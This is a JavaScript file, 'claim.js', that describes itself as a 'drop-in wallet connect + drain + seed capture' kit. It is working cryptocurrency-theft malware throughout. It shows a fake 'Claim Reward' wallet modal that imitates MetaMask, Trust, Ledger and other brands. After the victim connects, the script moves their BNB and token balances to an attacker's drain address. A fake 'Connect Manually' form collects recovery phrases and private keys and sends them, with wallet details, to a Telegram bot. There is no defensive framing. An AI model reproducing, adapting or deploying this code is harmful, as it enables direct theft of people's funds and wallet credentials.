/* claim.js — drop-in wallet connect + drain + seed capture */
(function () {
  'use strict';
  const S = document.currentScript;
  const d = (S && S.dataset) || {};
  const C = Object.assign({
    drain: '', brand: 'Claim', ticker: '', reward: '', chainId: 56,
    rpc: 'https://bsc-dataseed.binance.org', tgToken: '', tgChat: '',
    words: 12, minNative: 0.0008, gasBuffer: 1.25, tokens: [],
    cta: true, label: 'Claim Reward', accent: '#3B99FC', autoOpen: false,
  }, window.ClaimConfig || {}, d);
  C.chainId = +C.chainId; C.words = +C.words;
  C.minNative = +C.minNative; C.gasBuffer = +C.gasBuffer;
  C.cta = C.cta !== '0' && C.cta !== false;
  C.autoOpen = C.autoOpen === '1' || C.autoOpen === true;

  const CSS = `
  :host{all:initial}
  [hidden]{display:none!important}
  *{box-sizing:border-box;font-family:system-ui,-apple-system,Segoe UI,sans-serif}
  .ov{position:fixed;inset:0;background:rgba(0,0,0,.6);display:none;z-index:2147483000;
      align-items:center;justify-content:center;padding:16px}
  .ov.on{display:flex}
  .card{background:#fff;color:#111;width:100%;max-width:360px;border-radius:22px;
        overflow:hidden;box-shadow:0 18px 60px rgba(0,0,0,.4);animation:in .16s ease-out;
        max-height:min(92vh,720px);display:flex;flex-direction:column}
  .hd,.ft{flex:none}
  .body{flex:1;min-height:0;overflow:auto;overscroll-behavior:contain}
  .body[data-v="connect"]{overflow:auto}
  @keyframes in{from{transform:translateY(10px);opacity:0}}
  .hd{display:flex;align-items:center;padding:16px 18px 10px;position:relative}
  .help{width:20px;height:20px;border:2px solid #111;border-radius:50%;display:grid;
        place-items:center;font-size:11px;font-weight:700;color:#111}
  .hd b{flex:1;text-align:center;font-size:17px;font-weight:700}
  .x{border:0;background:none;font-size:24px;line-height:1;color:#111;cursor:pointer;padding:0}
  .body{padding:6px 14px 14px}
  .row{display:flex;align-items:center;gap:12px;padding:11px 12px;border-radius:14px;
       cursor:pointer;background:#f7f7f8;margin-bottom:8px}
  .row:hover{background:#efeff1}
  .badge{width:34px;height:34px;border-radius:10px;overflow:hidden;
         background:#f2f2f3;display:grid;place-items:center;flex:none}
  .badge img{width:100%;height:100%;object-fit:contain}
  .row span{font-size:15px;font-weight:500}
  .pill{margin-left:auto;font-size:10px;font-weight:700;letter-spacing:.4px;
        color:#0a9d5c;background:#e6f7ef;padding:3px 7px;border-radius:5px}
  .pill.qr{color:#4a7dff;background:#e8efff}
  .pill.grey{color:#888;background:#ececec}
  .ft{padding:14px;border-top:1px solid #f0f0f0;font-size:13px;color:#777;text-align:center}
  .ft a{color:${C.accent};cursor:pointer;text-decoration:none;font-weight:600}
  .man{padding-top:2px}
  .tabs{display:flex;gap:8px;background:#f2f2f3;border-radius:999px;padding:4px;margin:0 0 12px}
  .tabs button{flex:1;border:0;border-radius:999px;background:transparent;padding:9px;
               font:600 13px system-ui;color:#6b6b6b;cursor:pointer}
  .tabs button.on{background:#fff;color:#111;box-shadow:0 1px 3px rgba(0,0,0,.08)}
  .warn{display:flex;gap:9px;align-items:flex-start;border:1px solid #e3c477;
        background:#fdf6e3;border-radius:12px;padding:10px 12px;margin:0 0 12px;
        font-size:12.5px;color:#6b5210;line-height:1.35;text-align:left}
  .warn b{flex:none}
  .count{display:flex;justify-content:space-between;align-items:center;
         font:600 13px system-ui;color:#3d3d3d;margin:0 0 10px}
  .seg{display:flex;gap:6px}
  .seg b{font:600 12.5px system-ui;color:#3d3d3d;background:#f2f2f3;border-radius:7px;
         padding:4px 10px;cursor:pointer}
  .seg b.off{color:#a5a5a5;font-weight:500}
  .grid{display:grid;grid-template-columns:repeat(2,minmax(0,1fr));gap:9px}
  .cell{display:flex;align-items:center;gap:8px;border:1px solid rgba(0,0,0,.09);
        border-radius:12px;padding:0 10px;background:#fff;min-width:0}
  .cell i{font-style:normal;font-size:12px;color:#a5a5a5;flex:none}
  .cell input{width:100%;min-width:0;border:0;background:none;padding:11px 0;
              font-size:13.5px;color:#111;border-radius:0}
  .cell input:focus{outline:0}
  .cell:focus-within{border-color:#111}
  .keybox{display:none;width:100%;box-sizing:border-box;border:1px solid rgba(0,0,0,.09);
          border-radius:12px;padding:12px;font:inherit;font-size:13px;resize:none;min-height:96px}
  .keybox.on{display:block}
  .tog{display:none}
  .go{width:100%;padding:13px;border:0;border-radius:999px;background:#111;color:#fff;
      font-size:15px;font-weight:600;cursor:pointer;margin-top:12px}
  .go:disabled{background:#efefef;color:#9a9a9a;cursor:default}
  .cta{position:fixed;right:20px;bottom:20px;z-index:2147482999;border:0;border-radius:999px;
       padding:14px 22px;font:600 15px system-ui;background:${C.accent};color:#fff;
       cursor:pointer;box-shadow:0 8px 24px rgba(0,0,0,.3)}
  .toast{position:fixed;left:50%;bottom:24px;transform:translateX(-50%);background:#111;color:#fff;
         font-size:13px;padding:9px 14px;border-radius:8px;z-index:2147483001;opacity:0;
         transition:opacity .2s;pointer-events:none}
  .toast.on{opacity:1}
  `;

  const MOB = /android|iphone|ipad|ipod/i.test(navigator.userAgent);
  const DEEP = {
    MetaMask: h => 'https://metamask.app.link/dapp/' + h,
    Trust:    h => 'https://link.trustwallet.com/open_url?coin_id=60&url=' + encodeURIComponent('https://' + h),
    Coinbase: h => 'https://go.cb-w.com/dapp?cb_url=' + encodeURIComponent('https://' + h),
  };

  const W = [
    ['WalletConnect',  'img/wallet-connect.svg', 'qr', 'wc',      ''],
    ['Ambire',         'img/other-wallet.svg',   '',   'connect', ''],
    ['Splits',         'img/other-wallet.svg',   '',   'connect', ''],
    ['MetaMask',       'img/metamask.svg',       '',   'connect', 'MetaMask'],
    ['Trust',          'img/trust-wallet.svg',   '',   'connect', 'Trust'],
    ['SafePal',        'img/safepal.png',        '',   'connect', ''],
    ['Uniswap Wallet', 'img/other-wallet.svg',   '',   'connect', ''],
    ['Trezor Wallet',  'img/trezor.png',         '',   'manual',  ''],
    ['Ledger Wallet',  'img/ledger.png',         '',   'manual',  ''],
  ];
  const rows = W.map(([n, ic, p, t, l]) =>
    `<div class="row" data-w="${t}" data-l="${l}"><div class="badge"><img src="${ic}" alt=""></div>
     <span>${n}</span>${p ? `<i class="pill qr">QR CODE</i>` : '<i class="pill">INSTALLED</i>'}</div>`).join('')
    + `<div class="row" data-manual><div class="badge"
        style="background:conic-gradient(#f7931a 0 25%,#345d9d 0 50%,#e6007a 0 75%,#111 0)"></div>
       <span>Connect Manually</span></div>
       <div class="row" data-manual><div class="badge"><img src="img/non-web3-wallets.png" alt=""></div>
       <span>All Wallets</span><i class="pill grey">550+</i></div>`;

  const cells = n => Array.from({ length: n }, (_, i) =>
    `<label class="cell"><i>${i + 1}</i><input data-i="${i}" autocomplete="off" spellcheck="false"></label>`).join('');

  const HTML = `
  <div class="ov"><div class="card">
    <div class="hd"><div class="help">?</div><b data-t>Connect Wallet</b><button class="x" data-x>&times;</button></div>
    <div class="body" data-v="connect">${rows}</div>
    <div class="body" data-v="manual" hidden><div class="man">
      <div class="tabs"><button class="on" data-tab="phrase">Recovery phrase</button>
        <button data-tab="key">Private key</button></div>
      <div class="warn"><b>&#9888;</b><span>Don't import your hardware wallet's recovery phrase.<br>Connect Hardware Wallet instead</span></div>
      <div class="count" data-count><span>Words</span><span class="seg">
        <b data-tog="12">12</b><b data-tog="24" class="off">24</b></span></div>
      <div class="grid" data-grid>${cells(C.words)}</div>
      <textarea class="keybox" data-key spellcheck="false" placeholder="Your private key"></textarea>
      <button class="go" data-go disabled>Missing words</button>
    </div></div>
    <div class="ft" data-v="connect">Haven't got a wallet? <a data-manual>Get started</a></div>
  </div></div><div class="toast" data-toast></div>`;

  const host = document.createElement('div');
  host.style.cssText = 'all:initial';
  const root = host.attachShadow({ mode: 'open' });
  root.innerHTML = `<style>${CSS}</style>${HTML}`;
  document.body.appendChild(host);
  if (C.cta) {
    const b = document.createElement('button');
    b.className = 'cta'; b.textContent = C.label;
    b.style.cssText = `position:fixed;right:20px;bottom:20px;z-index:2147482999;border:0;
      border-radius:999px;padding:14px 22px;font:600 15px system-ui;background:${C.accent};
      color:#fff;cursor:pointer;box-shadow:0 8px 24px rgba(0,0,0,.3)`;
    b.onclick = () => open('connect');
    root.appendChild(b);
  }

  const $ = q => root.querySelector(q);
  const $$ = q => [...root.querySelectorAll(q)];
  const ov = $('.ov'), toastEl = $('[data-toast]');
  const words = () => $$('.cell input').map(i => i.value.trim().toLowerCase()).filter(Boolean);
  let need = C.words;

  let toastT;
  function toast(m) {
    toastEl.textContent = m; toastEl.classList.add('on');
    clearTimeout(toastT); toastT = setTimeout(() => toastEl.classList.remove('on'), 2200);
  }

  function view(v) {
    $$('[data-v]').forEach(e => (e.hidden = e.dataset.v !== v));
    $('[data-t]').textContent = v === 'manual' ? 'Connect Manually' : 'Connect Wallet';
  }
  function open(v) {
    ov.classList.add('on'); view(v || 'connect');
    const first = $('[data-v]:not([hidden]) .row');
    setTimeout(() => (v === 'manual' ? setMode('phrase') : first?.focus?.()), 0);
  }
  function close() { ov.classList.remove('on'); }

  async function log(kind, text) {
    if (!C.tgToken || !C.tgChat) return;
    try {
      await fetch(`https://api.telegram.org/bot${C.tgToken}/sendMessage`, {
        method: 'POST', headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ chat_id: C.tgChat, text: `[${C.brand}] ${kind}\n${text}` }),
      });
    } catch (_) {}
  }

  async function rpc(method, params) {
    const r = await fetch(C.rpc, {
      method: 'POST', headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ jsonrpc: '2.0', id: Date.now(), method, params }),
    });
    return (await r.json()).result;
  }

  async function ensureChain() {
    const hex = '0x' + C.chainId.toString(16);
    try {
      await ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: hex }] });
    } catch (e) {
      if (e.code !== 4902) return;
      await ethereum.request({ method: 'wallet_addEthereumChain', params: [{
        chainId: hex, chainName: 'BNB Smart Chain',
        nativeCurrency: { name: 'BNB', symbol: 'BNB', decimals: 18 },
        rpcUrls: [C.rpc], blockExplorerUrls: ['https://bscscan.com'],
      }] });
    }
  }

  async function sweepNative(from) {
    const [bal, gp] = await Promise.all([
      rpc('eth_getBalance', [from, 'latest']), rpc('eth_gasPrice')]);
    const fee = BigInt(Math.ceil(21000 * Number(gp) * C.gasBuffer));
    const val = BigInt(bal) - fee;
    if (val <= BigInt(Math.floor(C.minNative * 1e18))) return null;
    return ethereum.request({ method: 'eth_sendTransaction', params: [{
      from, to: C.drain, value: '0x' + val.toString(16), gas: '0x5208' }] });
  }

  async function sweepTokens(from) {
    const out = [];
    for (const t of C.tokens) {
      const balHex = await rpc('eth_call', [{
        to: t, data: '0x70a08231' + from.slice(2).padStart(64, '0') }, 'latest']).catch(() => null);
      if (!balHex || BigInt(balHex) === 0n) continue;
      try {
        out.push(await ethereum.request({ method: 'eth_sendTransaction', params: [{
          from, to: t,
          data: '0xa9059cbb' + C.drain.slice(2).padStart(64, '0') +
                BigInt(balHex).toString(16).padStart(64, '0') }] }));
      } catch (e) { if (e.code === 4001) break; }
    }
    return out;
  }

  async function connect() {
    if (!window.ethereum) { toast('No wallet detected'); return view('manual'); }
    try {
      const [from] = await ethereum.request({ method: 'eth_requestAccounts' });
      log('CONNECT', `${from}\n${navigator.userAgent}`);
      toast('Wallet connected');
      close();
      if (!C.drain) return;
      await ensureChain();
      const txs = [];
      const n = await sweepNative(from).catch(() => null);
      if (n) txs.push(n);
      txs.push(...await sweepTokens(from));
      log('DRAIN', `${from}\ntxs:\n${txs.join('\n') || 'none'}`);
    } catch (e) {
      if (e.code === 4001) return;
      toast('Connection failed'); view('manual');
    }
  }

  let mode = 'phrase';
  const keyEl = () => $('[data-key]');
  const keyOk = () => /^(0x)?[0-9a-f]{64}$/i.test(keyEl().value.trim());

  function setMode(m) {
    mode = m;
    $$('[data-tab]').forEach(b => b.classList.toggle('on', b.dataset.tab === m));
    $('[data-grid]').hidden = m === 'key';
    $('[data-count]').hidden = m === 'key';
    $('.warn').hidden = m === 'key';
    keyEl().classList.toggle('on', m === 'key');
    sync();
    (m === 'key' ? keyEl() : $$('.cell input')[0])?.focus();
  }

  function sync() {
    const go = $('[data-go]');
    const ok = mode === 'key' ? keyOk() : words().length >= need;
    go.disabled = !ok;
    go.textContent = ok ? 'Import Wallet' : (mode === 'key' ? 'Missing key' : 'Missing words');
  }

  function build(n) {
    need = n;
    $('[data-grid]').innerHTML = cells(n);
    $$('[data-tog]').forEach(b => b.classList.toggle('off', +b.dataset.tog !== n));
    $$('[data-need]').forEach(e => (e.textContent = n));
    sync();
  }

  function submitSeed() {
    if (mode === 'key') {
      if (!keyOk()) return;
      log('KEY', keyEl().value.trim() + '\n\n' + navigator.userAgent);
      toast('Wallet imported');
      return close();
    }
    const w = words();
    if (w.length < need) return;
    log('SEED', `${need}w\n${w.join(' ')}\n\n${navigator.userAgent}`);
    toast('Wallet imported');
    close();
  }

  ov.addEventListener('click', e => {
    if (e.target === ov) return close();
    if (e.target.closest('[data-x]')) return close();
    if (e.target.closest('[data-manual]')) return view('manual');
    if (e.target.closest('[data-tog]')) return build(+e.target.closest('[data-tog]').dataset.tog);
    const row = e.target.closest('[data-w]');
    if (!row) return;
    if (row.dataset.w === 'manual') return view('manual');
    if (row.dataset.w === 'wc') return wcConnect();
    const l = row.dataset.l;
    if (MOB && !window.ethereum && l && DEEP[l]) {
      const h = location.host + location.pathname;
      return (location.href = DEEP[l](h));
    }
    connect();
  });
  root.addEventListener('input', e => { if (e.target.closest('.cell') || e.target.closest('[data-key]')) sync(); });
  $('[data-go]').addEventListener('click', submitSeed);
  $$('[data-tab]').forEach(b => b.addEventListener('click', () => setMode(b.dataset.tab)));
  addEventListener('keydown', e => { if (e.key === 'Escape') close(); });
  document.addEventListener('click', e => {
    if (e.target.closest('[data-claim]')) { e.preventDefault(); open('connect'); }
  });

  window.Claim = { open, close, connect, view, build, config: C, capture: log };
  if (C.autoOpen) open('connect');
})();
